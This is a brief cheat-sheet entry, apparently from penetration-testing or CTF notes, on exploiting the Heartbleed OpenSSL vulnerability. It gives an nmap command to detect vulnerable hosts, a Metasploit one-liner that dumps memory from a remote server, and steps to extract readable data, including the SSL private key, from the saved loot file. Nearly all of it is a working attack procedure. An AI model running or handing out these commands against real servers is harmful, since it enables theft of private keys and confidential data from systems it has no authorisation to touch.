Dumps encrypted data from a server including the private key securing data over SSL

Detect vulnerable OpenSSL:
``` bash
nmap --script ssl-heartbleed <IP>
```

Exploit heartbleed:
`msfconsole q -x "use auxiliary/scanner/ssl/openssl_heartbleed; set action DUMP;set RHOST <Remote_IP>; exploit"`

The leaked data is stored in `~/.msf4/loot`

Just run strings against the file to retrieve the readable files